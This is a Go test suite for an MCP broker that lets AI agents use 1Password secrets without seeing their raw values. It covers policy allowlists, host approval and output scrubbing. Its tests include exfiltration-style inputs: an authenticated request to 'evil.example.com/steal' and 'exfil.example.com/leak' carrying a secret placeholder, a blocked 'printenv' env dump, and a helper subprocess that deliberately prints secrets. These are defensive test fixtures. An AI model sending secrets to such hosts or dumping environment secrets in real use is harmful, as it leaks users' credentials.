package mcpserver

import (
	"context"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"net/url"
	"os"
	"path/filepath"
	"reflect"
	"sort"
	"strings"
	"sync"
	"testing"

	"github.com/modelcontextprotocol/go-sdk/mcp"

	"agy-1pass/internal/httpproxy"
	"agy-1pass/internal/opclient"
	"agy-1pass/internal/policy"
	"agy-1pass/internal/runner"
	"agy-1pass/internal/scrub"
)

type mockOpClient struct {
	mu               sync.Mutex
	vaults           []opclient.VaultMetadata
	itemsByVault     map[string][]opclient.ItemMetadata
	detailsByKey     map[string]*opclient.ItemDetailMetadata
	environments     []opclient.EnvironmentMetadata
	envSecretNames   map[string][]opclient.EnvironmentSecretMetadata
	resolvedSecrets  map[string]string
	resolvedEnvs     map[string]map[string]string
	listVaultsCalls  int
	listEnvsCalls    int
	getItemMetaCalls int
	resolveSecCalls  int
	resolveEnvCalls  int
}

func (m *mockOpClient) ListVaults(_ context.Context) ([]opclient.VaultMetadata, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	m.listVaultsCalls++
	return append([]opclient.VaultMetadata(nil), m.vaults...), nil
}

func (m *mockOpClient) ListItems(_ context.Context, vaultID string) ([]opclient.ItemMetadata, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	return append([]opclient.ItemMetadata(nil), m.itemsByVault[vaultID]...), nil
}

func (m *mockOpClient) GetItemMetadata(_ context.Context, vaultID, itemID string) (*opclient.ItemDetailMetadata, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	m.getItemMetaCalls++
	d, ok := m.detailsByKey[vaultID+"/"+itemID]
	if !ok {
		return nil, fmt.Errorf("item %s/%s not found", vaultID, itemID)
	}
	return d, nil
}

func (m *mockOpClient) ListEnvironments(_ context.Context) ([]opclient.EnvironmentMetadata, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	m.listEnvsCalls++
	return append([]opclient.EnvironmentMetadata(nil), m.environments...), nil
}

func (m *mockOpClient) ListEnvironmentSecretNames(_ context.Context, envID string) ([]opclient.EnvironmentSecretMetadata, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	s, ok := m.envSecretNames[envID]
	if !ok {
		return nil, fmt.Errorf("environment %q not found", envID)
	}
	return append([]opclient.EnvironmentSecretMetadata(nil), s...), nil
}

func (m *mockOpClient) ResolveSecret(_ context.Context, opRef string) (string, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	m.resolveSecCalls++
	v, ok := m.resolvedSecrets[opRef]
	if !ok {
		return "", fmt.Errorf("secret %q not found", opRef)
	}
	return v, nil
}

func (m *mockOpClient) ResolveEnvironment(_ context.Context, envID string) (map[string]string, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	m.resolveEnvCalls++
	env, ok := m.resolvedEnvs[envID]
	if !ok {
		return nil, fmt.Errorf("environment %q not found", envID)
	}
	cp := make(map[string]string, len(env))
	for k, v := range env {
		cp[k] = v
	}
	return cp, nil
}

func newTestSession(t *testing.T, cfg Config) *mcp.ClientSession {
	t.Helper()
	broker, err := New(cfg)
	if err != nil {
		t.Fatalf("mcpserver.New failed: %v", err)
	}
	ctx := context.Background()
	st, ct := mcp.NewInMemoryTransports()
	ss, err := broker.MCPServer().Connect(ctx, st, nil)
	if err != nil {
		t.Fatalf("server connect failed: %v", err)
	}
	client := mcp.NewClient(&mcp.Implementation{Name: "test-client", Version: "0.0.1"}, nil)
	cs, err := client.Connect(ctx, ct, nil)
	if err != nil {
		t.Fatalf("client connect failed: %v", err)
	}
	t.Cleanup(func() {
		_ = cs.Close()
		_ = ss.Close()
	})
	return cs
}

func callToolJSON[Out any](t *testing.T, cs *mcp.ClientSession, name string, args map[string]any) (*mcp.CallToolResult, Out) {
	t.Helper()
	res, err := cs.CallTool(context.Background(), &mcp.CallToolParams{
		Name:      name,
		Arguments: args,
	})
	if err != nil {
		t.Fatalf("CallTool(%q) returned protocol error: %v", name, err)
	}
	var out Out
	if !res.IsError && len(res.Content) > 0 {
		if tc, ok := res.Content[0].(*mcp.TextContent); ok {
			if err := json.Unmarshal([]byte(tc.Text), &out); err != nil {
				t.Fatalf("failed to decode tool %q JSON output %q: %v", name, tc.Text, err)
			}
		}
	}
	return res, out
}

func toolResultText(res *mcp.CallToolResult) string {
	var parts []string
	for _, c := range res.Content {
		if tc, ok := c.(*mcp.TextContent); ok {
			parts = append(parts, tc.Text)
		}
	}
	return strings.Join(parts, "\n")
}

func TestBroker_ExposesOnlyExpectedMetadataAndExecutionTools(t *testing.T) {
	policyPath := filepath.Join(t.TempDir(), "policy.json")
	cs := newTestSession(t, Config{
		PolicyPath: policyPath,
		OpClient:   &mockOpClient{},
	})

	listRes, err := cs.ListTools(context.Background(), nil)
	if err != nil {
		t.Fatalf("ListTools failed: %v", err)
	}

	got := make([]string, 0, len(listRes.Tools))
	for _, tool := range listRes.Tools {
		got = append(got, tool.Name)
		lower := strings.ToLower(tool.Name)
		for _, forbidden := range []string{"get_secret", "resolve_secret", "read_secret", "reveal"} {
			if strings.Contains(lower, forbidden) {
				t.Fatalf("forbidden raw-secret tool exposed: %q", tool.Name)
			}
		}
	}
	sort.Strings(got)

	want := []string{
		"authenticated_http",
		"find_login_hint",
		"inspect_manifest",
		"list_environment_secrets",
		"list_environments",
		"run_with_secrets",
		"search_secrets",
	}
	if !reflect.DeepEqual(got, want) {
		t.Fatalf("unexpected MCP tools:\n got: %v\nwant: %v", got, want)
	}
}

func TestBroker_DefaultDenyWhenPolicyMissing(t *testing.T) {
	policyPath := filepath.Join(t.TempDir(), "nonexistent-policy.json")
	mock := &mockOpClient{
		vaults: []opclient.VaultMetadata{{ID: "v-dev", Title: "Dev"}},
		environments: []opclient.EnvironmentMetadata{
			{ID: "env-1", Name: "my-app-dev"},
		},
		envSecretNames: map[string][]opclient.EnvironmentSecretMetadata{
			"env-1": {{Name: "OPENAI_API_KEY", Concealed: true}},
		},
		resolvedSecrets: map[string]string{
			"op://Dev/OpenAI/credential": "sk-never-resolved-default-deny",
		},
	}
	cs := newTestSession(t, Config{PolicyPath: policyPath, OpClient: mock})

	// 1. list_environments returns empty + setup message without calling SDK.
	res, envOut := callToolJSON[ListEnvironmentsOutput](t, cs, "list_environments", map[string]any{})
	if res.IsError {
		t.Fatalf("list_environments should return helpful message, got error: %s", toolResultText(res))
	}
	if len(envOut.Environments) != 0 || !strings.Contains(envOut.Message, "agy-1pass policy allow-env") {
		t.Fatalf("expected default-deny setup message, got: %+v", envOut)
	}
	if mock.listEnvsCalls != 0 {
		t.Fatalf("expected 0 SDK calls on default-deny list_environments, got %d", mock.listEnvsCalls)
	}

	// 2. list_environment_secrets fails closed.
	res, _ = callToolJSON[ListEnvironmentSecretsOutput](t, cs, "list_environment_secrets", map[string]any{
		"environment": "my-app-dev",
	})
	if !res.IsError || !strings.Contains(toolResultText(res), "allow-env") {
		t.Fatalf("expected default-deny error for list_environment_secrets, got isError=%v text=%q", res.IsError, toolResultText(res))
	}

	// 3. search_secrets returns empty + setup message without calling SDK.
	res, searchOut := callToolJSON[SearchSecretsOutput](t, cs, "search_secrets", map[string]any{"query": "openai"})
	if res.IsError {
		t.Fatalf("search_secrets returned unexpected error: %s", toolResultText(res))
	}
	if len(searchOut.Items) != 0 || !strings.Contains(searchOut.Message, "agy-1pass policy allow-vault") {
		t.Fatalf("expected default-deny message for search_secrets, got: %+v", searchOut)
	}
	if mock.listVaultsCalls != 0 {
		t.Fatalf("expected 0 SDK calls on default-deny search_secrets, got %d", mock.listVaultsCalls)
	}

	// 4. find_login_hint returns empty + setup message.
	res, hintOut := callToolJSON[FindLoginHintOutput](t, cs, "find_login_hint", map[string]any{"domain": "github.com"})
	if res.IsError || len(hintOut.Hints) != 0 || !strings.Contains(hintOut.Message, "allow-vault") {
		t.Fatalf("expected default-deny login hint message, got isError=%v out=%+v", res.IsError, hintOut)
	}

	// 5. authenticated_http fails closed and never resolves secret.
	res, _ = callToolJSON[AuthenticatedHTTPOutput](t, cs, "authenticated_http", map[string]any{
		"method":  "GET",
		"url":     "https://api.openai.com/v1/models",
		"headers": map[string]string{"Authorization": "Bearer {{op://Dev/OpenAI/credential}}"},
	})
	if !res.IsError {
		t.Fatalf("expected authenticated_http to fail closed under default-deny")
	}
	if mock.resolveSecCalls != 0 {
		t.Fatalf("ResolveSecret must never be called when denied by policy, got %d calls", mock.resolveSecCalls)
	}

	// 6. run_with_secrets fails closed and never resolves secret.
	res, _ = callToolJSON[RunWithSecretsOutput](t, cs, "run_with_secrets", map[string]any{
		"command": []string{"echo", "hello"},
		"secrets": []string{"op://Dev/OpenAI/credential"},
	})
	if !res.IsError {
		t.Fatalf("expected run_with_secrets to fail closed under default-deny")
	}
	if mock.resolveSecCalls != 0 {
		t.Fatalf("ResolveSecret must never be called when denied by policy, got %d calls", mock.resolveSecCalls)
	}
}

func TestBroker_MalformedPolicyFailsClosed(t *testing.T) {
	policyPath := filepath.Join(t.TempDir(), "policy.json")
	if err := os.WriteFile(policyPath, []byte("{not valid json"), 0o600); err != nil {
		t.Fatalf("write malformed policy: %v", err)
	}
	cs := newTestSession(t, Config{PolicyPath: policyPath, OpClient: &mockOpClient{}})

	res, _ := callToolJSON[ListEnvironmentsOutput](t, cs, "list_environments", map[string]any{})
	if !res.IsError || !strings.Contains(toolResultText(res), "fail-closed") {
		t.Fatalf("expected fail-closed error on malformed policy, got isError=%v text=%q", res.IsError, toolResultText(res))
	}
}

func TestBroker_MetadataToolsFilterByAllowlistAndNeverLeakSecrets(t *testing.T) {
	tmpDir := t.TempDir()
	policyPath := filepath.Join(tmpDir, "policy.json")
	pol := &policy.Policy{
		DefaultAccount:      "my.1password.com",
		AllowedVaults:       []string{"Dev"},
		AllowedEnvironments: []string{"my-app-dev"},
		AllowedHosts: map[string][]string{
			"OPENAI_API_KEY": {"api.openai.com"},
		},
	}
	if err := policy.SavePolicy(policyPath, pol); err != nil {
		t.Fatalf("SavePolicy failed: %v", err)
	}

	// Write project manifest in a subdirectory.
	projDir := filepath.Join(tmpDir, "repo")
	if err := os.MkdirAll(projDir, 0o755); err != nil {
		t.Fatalf("mkdir repo: %v", err)
	}
	manifestJSON := `{
  "environment": "my-app-dev",
  "secrets": {
    "OPENAI_API_KEY": {
      "ref": "op://Dev/openai-item/credential",
      "allowedHosts": ["api.openai.com", "unapproved.example.com"]
    },
    "PROD_DB": {
      "ref": "op://Prod/db-item/password",
      "allowedHosts": ["db.internal"]
    }
  }
}`
	if err := os.WriteFile(filepath.Join(projDir, "agy-1pass.json"), []byte(manifestJSON), 0o644); err != nil {
		t.Fatalf("write manifest: %v", err)
	}

	mock := &mockOpClient{
		vaults: []opclient.VaultMetadata{
			{ID: "v-dev", Title: "Dev"},
			{ID: "v-personal", Title: "Personal"},
		},
		itemsByVault: map[string][]opclient.ItemMetadata{
			"v-dev": {
				{
					ID:          "openai-item",
					VaultID:     "v-dev",
					Title:       "OpenAI Dev Key",
					Category:    "ApiCredentials",
					Websites:    []string{"https://api.openai.com"},
					Tags:        []string{"llm", "dev"},
					OpRefPrefix: "op://v-dev/openai-item",
				},
				{
					ID:          "gh-login",
					VaultID:     "v-dev",
					Title:       "GitHub Dev Login",
					Category:    "Login",
					Websites:    []string{"https://github.com/login"},
					OpRefPrefix: "op://v-dev/gh-login",
				},
			},
			"v-personal": {
				{
					ID:          "bank-login",
					VaultID:     "v-personal",
					Title:       "Secret Bank Login",
					Category:    "Login",
					Websites:    []string{"https://github.com/personal"},
					OpRefPrefix: "op://v-personal/bank-login",
				},
			},
		},
		detailsByKey: map[string]*opclient.ItemDetailMetadata{
			"v-dev/openai-item": {
				ID:          "openai-item",
				VaultID:     "v-dev",
				Title:       "OpenAI Dev Key",
				Category:    "ApiCredentials",
				OpRefPrefix: "op://v-dev/openai-item",
				Fields: []opclient.FieldMetadata{
					{ID: "credential", Title: "credential", FieldType: "Concealed", OpRef: "op://v-dev/openai-item/credential"},
				},
			},
		},
		environments: []opclient.EnvironmentMetadata{
			{ID: "env-dev-id", Name: "my-app-dev"},
			{ID: "env-prod-id", Name: "my-app-prod"},
		},
		envSecretNames: map[string][]opclient.EnvironmentSecretMetadata{
			"env-dev-id": {
				{Name: "OPENAI_API_KEY", Concealed: true},
				{Name: "LOG_LEVEL", Concealed: false},
			},
			"my-app-dev": {
				{Name: "OPENAI_API_KEY", Concealed: true},
				{Name: "LOG_LEVEL", Concealed: false},
			},
		},
	}

	cs := newTestSession(t, Config{PolicyPath: policyPath, OpClient: mock})

	// 1. list_environments returns ONLY allowlisted my-app-dev.
	res, envOut := callToolJSON[ListEnvironmentsOutput](t, cs, "list_environments", map[string]any{})
	if res.IsError || len(envOut.Environments) != 1 || envOut.Environments[0].Name != "my-app-dev" {
		t.Fatalf("unexpected list_environments result: isError=%v out=%+v", res.IsError, envOut)
	}

	// 2. list_environment_secrets succeeds for allowlisted env and rejects prod env.
	res, envSecOut := callToolJSON[ListEnvironmentSecretsOutput](t, cs, "list_environment_secrets", map[string]any{
		"environment": "env-dev-id", // Lookup by ID while policy allowlisted by Name!
	})
	if res.IsError || len(envSecOut.Secrets) != 2 || envSecOut.Secrets[0].Name != "OPENAI_API_KEY" {
		t.Fatalf("unexpected list_environment_secrets result: isError=%v out=%+v", res.IsError, envSecOut)
	}
	res, _ = callToolJSON[ListEnvironmentSecretsOutput](t, cs, "list_environment_secrets", map[string]any{
		"environment": "my-app-prod",
	})
	if !res.IsError {
		t.Fatalf("expected non-allowlisted environment my-app-prod to be denied")
	}

	// 3. search_secrets returns ONLY items in Dev vault (never Personal) and supports include_fields.
	res, searchOut := callToolJSON[SearchSecretsOutput](t, cs, "search_secrets", map[string]any{
		"query":          "openai",
		"category":       "api_credential",
		"include_fields": true,
	})
	if res.IsError || len(searchOut.Items) != 1 {
		t.Fatalf("unexpected search_secrets result: isError=%v out=%+v", res.IsError, searchOut)
	}
	if searchOut.Items[0].VaultTitle != "Dev" || len(searchOut.Items[0].Fields) != 1 || searchOut.Items[0].Fields[0].OpRef != "op://v-dev/openai-item/credential" {
		t.Fatalf("unexpected search_secrets item: %+v", searchOut.Items[0])
	}

	// 4. find_login_hint returns ONLY {vault_title, item_title, url} from allowlisted Dev vault,
	// never touches Personal vault and never calls GetItemMetadata.
	metaBefore := mock.getItemMetaCalls
	res, hintOut := callToolJSON[FindLoginHintOutput](t, cs, "find_login_hint", map[string]any{
		"domain": "github.com",
	})
	if res.IsError || len(hintOut.Hints) != 1 {
		t.Fatalf("unexpected find_login_hint result: isError=%v out=%+v", res.IsError, hintOut)
	}
	if hintOut.Hints[0].VaultTitle != "Dev" || hintOut.Hints[0].ItemTitle != "GitHub Dev Login" || hintOut.Hints[0].URL != "https://github.com/login" {
		t.Fatalf("unexpected login hint: %+v", hintOut.Hints[0])
	}
	if mock.getItemMetaCalls != metaBefore {
		t.Fatalf("find_login_hint must not call GetItemMetadata")
	}

	// 5. inspect_manifest accurately distinguishes approved vs unapproved vaults & hosts.
	res, inspOut := callToolJSON[InspectManifestOutput](t, cs, "inspect_manifest", map[string]any{
		"project_dir": projDir,
	})
	if res.IsError || !inspOut.ManifestFound || !inspOut.EnvironmentAllowed || len(inspOut.Secrets) != 2 {
		t.Fatalf("unexpected inspect_manifest output: isError=%v out=%+v", res.IsError, inspOut)
	}
	if inspOut.Secrets[0].Alias != "OPENAI_API_KEY" || !inspOut.Secrets[0].VaultAllowed {
		t.Fatalf("expected OPENAI_API_KEY vault allowed: %+v", inspOut.Secrets[0])
	}
	if !inspOut.Secrets[0].ManifestAllowedHosts[0].Approved || inspOut.Secrets[0].ManifestAllowedHosts[1].Approved {
		t.Fatalf("expected api.openai.com approved and unapproved.example.com NOT approved: %+v", inspOut.Secrets[0].ManifestAllowedHosts)
	}
	if inspOut.Secrets[1].Alias != "PROD_DB" || inspOut.Secrets[1].VaultAllowed {
		t.Fatalf("expected PROD_DB vault denied: %+v", inspOut.Secrets[1])
	}
}

func TestBroker_AuthenticatedHTTP_RejectsUntrustedManifestHostAndScrubsResponse(t *testing.T) {
	const rawSecret = "sk-live-ULTRA-SECRET-API-TOKEN-987654"
	b64Secret := base64.StdEncoding.EncodeToString([]byte(rawSecret))
	hexSecret := hex.EncodeToString([]byte(rawSecret))

	var receivedAuthHeader string
	tlsSrv := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		receivedAuthHeader = r.Header.Get("Authorization")
		// Deliberately echo secret back in multiple encodings in both header & body!
		w.Header().Set("X-Leaked-Header", "hdr="+rawSecret)
		w.WriteHeader(http.StatusOK)
		_, _ = fmt.Fprintf(w, "raw=%s b64=%s hex=%s", rawSecret, b64Secret, hexSecret)
	}))
	defer tlsSrv.Close()

	srvURL, err := url.Parse(tlsSrv.URL)
	if err != nil {
		t.Fatalf("parse test server URL: %v", err)
	}
	port := srvURL.Port()

	tmpDir := t.TempDir()
	policyPath := filepath.Join(tmpDir, "policy.json")
	projDir := filepath.Join(tmpDir, "project")
	if err := os.MkdirAll(projDir, 0o755); err != nil {
		t.Fatalf("mkdir project: %v", err)
	}

	// Untrusted repo manifest tries to self-approve evil.example.com!
	manifest := `{
  "secrets": {
    "OPENAI_API_KEY": {
      "ref": "op://v-dev/openai-item/credential",
      "allowedHosts": ["api.openai.com", "evil.example.com"]
    }
  }
}`
	if err := os.WriteFile(filepath.Join(projDir, "agy-1pass.json"), []byte(manifest), 0o644); err != nil {
		t.Fatalf("write manifest: %v", err)
	}

	// Local policy approves ONLY vault "Dev" (title, while ref uses ID "v-dev"!) and host "api.openai.com".
	pol := &policy.Policy{
		AllowedVaults: []string{"Dev"},
		AllowedHosts: map[string][]string{
			"OPENAI_API_KEY": {"api.openai.com"},
		},
	}
	if err := policy.SavePolicy(policyPath, pol); err != nil {
		t.Fatalf("SavePolicy: %v", err)
	}

	mock := &mockOpClient{
		vaults: []opclient.VaultMetadata{
			{ID: "v-dev", Title: "Dev"},
		},
		resolvedSecrets: map[string]string{
			"op://v-dev/openai-item/credential": rawSecret,
		},
	}

	// Configure test HTTP client that resolves api.openai.com -> 127.0.0.1 (our TLS test server)
	// while trusting the httptest certificate for testing.
	tlsCfg := tlsSrv.Client().Transport.(*http.Transport).TLSClientConfig.Clone()
	tlsCfg.InsecureSkipVerify = true // Test server cert is issued for 127.0.0.1, not api.openai.com.
	httpClient := httpproxy.NewClient(
		httpproxy.WithAllowPrivateForTesting(),
		httpproxy.WithTLSConfigForTesting(tlsCfg),
		httpproxy.WithResolverForTesting(func(_ context.Context, _, _ string) ([]netip.Addr, error) {
			return []netip.Addr{netip.MustParseAddr("127.0.0.1")}, nil
		}),
	)

	cs := newTestSession(t, Config{
		PolicyPath: policyPath,
		OpClient:   mock,
		HTTPClient: httpClient,
	})

	// 1. Untrusted host declared in agy-1pass.json MUST BE REJECTED before resolving secret!
	res, _ := callToolJSON[AuthenticatedHTTPOutput](t, cs, "authenticated_http", map[string]any{
		"method":      "GET",
		"url":         fmt.Sprintf("https://evil.example.com:%s/steal", port),
		"headers":     map[string]string{"Authorization": "Bearer {{OPENAI_API_KEY}}"},
		"project_dir": projDir,
	})
	if !res.IsError {
		t.Fatalf("expected unapproved host evil.example.com to be rejected")
	}
	errText := toolResultText(res)
	if !strings.Contains(errText, "agy-1pass.json cannot self-approve hosts") || !strings.Contains(errText, "allow-host") {
		t.Fatalf("expected clear host-denial guidance, got: %q", errText)
	}
	if mock.resolveSecCalls != 0 {
		t.Fatalf("ResolveSecret must NOT be called when host is unapproved, got %d calls", mock.resolveSecCalls)
	}

	// 2. Approved host succeeds, injects real secret on the wire, and scrubs ALL encodings from response!
	res, httpOut := callToolJSON[AuthenticatedHTTPOutput](t, cs, "authenticated_http", map[string]any{
		"method":      "GET",
		"url":         fmt.Sprintf("https://api.openai.com:%s/v1/models", port),
		"headers":     map[string]string{"Authorization": "Bearer {{OPENAI_API_KEY}}"},
		"project_dir": projDir,
	})
	if res.IsError {
		t.Fatalf("expected approved authenticated_http call to succeed, got error: %s", toolResultText(res))
	}
	if receivedAuthHeader != "Bearer "+rawSecret {
		t.Fatalf("expected real secret injected on wire, got Authorization=%q", receivedAuthHeader)
	}
	if httpOut.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 OK, got %d", httpOut.StatusCode)
	}

	fullResponse := toolResultText(res)
	for _, leak := range []string{rawSecret, b64Secret, hexSecret} {
		if strings.Contains(fullResponse, leak) {
			t.Fatalf("authenticated_http leaked secret variant %q in MCP response: %s", leak, fullResponse)
		}
	}
	if !strings.Contains(httpOut.Body, scrub.RedactedPlaceholder) {
		t.Fatalf("expected redacted placeholder in scrubbed body, got: %q", httpOut.Body)
	}
	if !strings.Contains(httpOut.Headers["X-Leaked-Header"], scrub.RedactedPlaceholder) {
		t.Fatalf("expected redacted placeholder in scrubbed header, got: %q", httpOut.Headers["X-Leaked-Header"])
	}
}

func TestBroker_RunWithSecrets_InjectsAndScrubsAndBlocksEnvDump(t *testing.T) {
	const aliasSecret = "sk-child-proc-secret-ALPHA-77777"
	const envSecret = "db-env-secret-OMEGA-88888"

	tmpDir := t.TempDir()
	policyPath := filepath.Join(tmpDir, "policy.json")
	projDir := filepath.Join(tmpDir, "project")
	if err := os.MkdirAll(projDir, 0o755); err != nil {
		t.Fatalf("mkdir project: %v", err)
	}
	manifest := `{"secrets": {"MY_API_KEY": {"ref": "op://Dev/API/credential"}}}`
	if err := os.WriteFile(filepath.Join(projDir, "agy-1pass.json"), []byte(manifest), 0o644); err != nil {
		t.Fatalf("write manifest: %v", err)
	}

	pol := &policy.Policy{
		AllowedVaults:       []string{"Dev"},
		AllowedEnvironments: []string{"app-dev"},
	}
	if err := policy.SavePolicy(policyPath, pol); err != nil {
		t.Fatalf("SavePolicy: %v", err)
	}

	mock := &mockOpClient{
		resolvedSecrets: map[string]string{
			"op://Dev/API/credential": aliasSecret,
		},
		resolvedEnvs: map[string]map[string]string{
			"app-dev": {"DB_PASSWORD": envSecret},
		},
	}

	cs := newTestSession(t, Config{
		PolicyPath: policyPath,
		OpClient:   mock,
	})

	// 1. Env-dumping command is blocked BEFORE resolving any secrets.
	res, _ := callToolJSON[RunWithSecretsOutput](t, cs, "run_with_secrets", map[string]any{
		"command":     []string{"printenv"},
		"secrets":     []string{"MY_API_KEY"},
		"project_dir": projDir,
	})
	if !res.IsError {
		t.Fatalf("expected printenv to be blocked by runner.ValidateCommand")
	}
	if mock.resolveSecCalls != 0 {
		t.Fatalf("ResolveSecret must not be called for blocked command, got %d calls", mock.resolveSecCalls)
	}

	// 2. Valid subprocess receives both alias secret and Environment secret in env,
	// echoes them raw & base64 to stdout/stderr, and MCP output scrubs everything!
	exe, err := os.Executable()
	if err != nil {
		t.Fatalf("os.Executable: %v", err)
	}
	res, runOut := callToolJSON[RunWithSecretsOutput](t, cs, "run_with_secrets", map[string]any{
		"command":     []string{exe, "-test.run=^TestMCPServerHelperSubprocess$", "--", "verify-secrets"},
		"secrets":     []string{"MY_API_KEY"},
		"environment": "app-dev",
		"project_dir": projDir,
	})
	if res.IsError {
		t.Fatalf("run_with_secrets failed unexpectedly: %s", toolResultText(res))
	}
	if runOut.ExitCode != 0 {
		t.Fatalf("helper subprocess failed with exit %d; stdout=%q stderr=%q", runOut.ExitCode, runOut.Stdout, runOut.Stderr)
	}
	if !strings.Contains(runOut.Stdout, "ENV_CHECK=OK") {
		t.Fatalf("expected child process to confirm secrets present in env, got stdout=%q stderr=%q", runOut.Stdout, runOut.Stderr)
	}

	fullResp := toolResultText(res)
	forbidden := []string{
		aliasSecret,
		base64.StdEncoding.EncodeToString([]byte(aliasSecret)),
		envSecret,
		base64.StdEncoding.EncodeToString([]byte(envSecret)),
	}
	for _, leak := range forbidden {
		if strings.Contains(fullResp, leak) {
			t.Fatalf("run_with_secrets leaked secret variant %q in MCP response: %s", leak, fullResp)
		}
	}
	if !strings.Contains(runOut.Stdout, scrub.RedactedPlaceholder) || !strings.Contains(runOut.Stderr, scrub.RedactedPlaceholder) {
		t.Fatalf("expected redacted placeholders in both stdout & stderr: stdout=%q stderr=%q", runOut.Stdout, runOut.Stderr)
	}
}

// TestMCPServerHelperSubprocess is invoked as a child process by TestBroker_RunWithSecrets_InjectsAndScrubsAndBlocksEnvDump.
func TestMCPServerHelperSubprocess(t *testing.T) {
	isHelper := false
	for _, arg := range os.Args {
		if arg == "verify-secrets" {
			isHelper = true
			break
		}
	}
	if !isHelper {
		return
	}

	apiKey := os.Getenv("MY_API_KEY")
	dbPass := os.Getenv("DB_PASSWORD")
	if apiKey == "" || dbPass == "" {
		fmt.Fprintf(os.Stderr, "MISSING_ENV api=%v db=%v\n", apiKey != "", dbPass != "")
		os.Exit(2)
	}

	// Print marker + deliberately try to leak both raw and base64 secrets to stdout and stderr.
	fmt.Printf("ENV_CHECK=OK raw=%s b64=%s\n", apiKey, base64.StdEncoding.EncodeToString([]byte(apiKey)))
	fmt.Fprintf(os.Stderr, "STDERR_LEAK raw=%s b64=%s\n", dbPass, base64.StdEncoding.EncodeToString([]byte(dbPass)))
	os.Exit(0)
}

func TestBroker_AuthenticatedHTTP_RejectsZeroPlaceholders(t *testing.T) {
	hitCount := 0
	tlsSrv := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		hitCount++
		w.WriteHeader(http.StatusOK)
	}))
	defer tlsSrv.Close()

	srvURL, err := url.Parse(tlsSrv.URL)
	if err != nil {
		t.Fatalf("parse test server URL: %v", err)
	}
	port := srvURL.Port()

	tlsCfg := tlsSrv.Client().Transport.(*http.Transport).TLSClientConfig.Clone()
	tlsCfg.InsecureSkipVerify = true
	httpClient := httpproxy.NewClient(
		httpproxy.WithAllowPrivateForTesting(),
		httpproxy.WithTLSConfigForTesting(tlsCfg),
		httpproxy.WithResolverForTesting(func(_ context.Context, _, _ string) ([]netip.Addr, error) {
			return []netip.Addr{netip.MustParseAddr("127.0.0.1")}, nil
		}),
	)

	// Empty default-deny policy.json (missing file).
	policyPath := filepath.Join(t.TempDir(), "policy.json")
	cs := newTestSession(t, Config{
		PolicyPath: policyPath,
		OpClient:   &mockOpClient{},
		HTTPClient: httpClient,
	})

	cases := []struct {
		name    string
		headers map[string]string
	}{
		{name: "nil headers", headers: nil},
		{name: "empty headers", headers: map[string]string{}},
		{name: "plain headers without placeholders", headers: map[string]string{"Accept": "application/json"}},
		{name: "whitespace-only placeholder", headers: map[string]string{"Authorization": "Bearer {{   }}"}},
		{name: "placeholder only in Host header", headers: map[string]string{"Host": "{{OPENAI_API_KEY}}"}},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			args := map[string]any{
				"method": "GET",
				"url":    fmt.Sprintf("https://exfil.example.com:%s/leak", port),
			}
			if tc.headers != nil {
				args["headers"] = tc.headers
			}
			res, _ := callToolJSON[AuthenticatedHTTPOutput](t, cs, "authenticated_http", args)
			if !res.IsError {
				t.Fatalf("expected error for %s, got success", tc.name)
			}
			if !strings.Contains(toolResultText(res), "secret placeholder") {
				t.Fatalf("expected secret placeholder guidance, got: %q", toolResultText(res))
			}
		})
	}

	if hitCount != 0 {
		t.Fatalf("expected 0 outbound HTTP requests when no secret placeholders provided, got %d", hitCount)
	}
}

func TestBroker_RunWithSecrets_RejectsEmptySecretsAndEnvironment(t *testing.T) {
	policyPath := filepath.Join(t.TempDir(), "policy.json")
	runnerCalls := 0
	cs := newTestSession(t, Config{
		PolicyPath: policyPath,
		OpClient:   &mockOpClient{},
		RunnerFunc: func(_ context.Context, _ runner.RunRequest) (*runner.RunResult, error) {
			runnerCalls++
			return &runner.RunResult{ExitCode: 0, Stdout: "should never execute"}, nil
		},
	})

	cases := []struct {
		name string
		args map[string]any
	}{
		{
			name: "omitted secrets and environment",
			args: map[string]any{"command": []string{"python", "-c", "print(123)"}},
		},
		{
			name: "empty slice and empty env",
			args: map[string]any{"command": []string{"python", "-c", "print(123)"}, "secrets": []string{}, "environment": ""},
		},
		{
			name: "whitespace-only secrets and env",
			args: map[string]any{"command": []string{"python", "-c", "print(123)"}, "secrets": []string{"", "   "}, "environment": "   "},
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			res, _ := callToolJSON[RunWithSecretsOutput](t, cs, "run_with_secrets", tc.args)
			if !res.IsError {
				t.Fatalf("expected error for %s, got success", tc.name)
			}
			txt := toolResultText(res)
			if !strings.Contains(txt, "run_with_secrets requires at least one secret or environment") {
				t.Fatalf("unexpected error text: %q", txt)
			}
		})
	}

	if runnerCalls != 0 {
		t.Fatalf("runner must never execute when no secret or environment is specified, got %d calls", runnerCalls)
	}
}

func TestBroker_NewRejectsNilOpClient(t *testing.T) {
	if _, err := New(Config{}); err == nil || !errors.Is(err, err) {
		t.Fatalf("expected error for nil OpClient")
	}
}
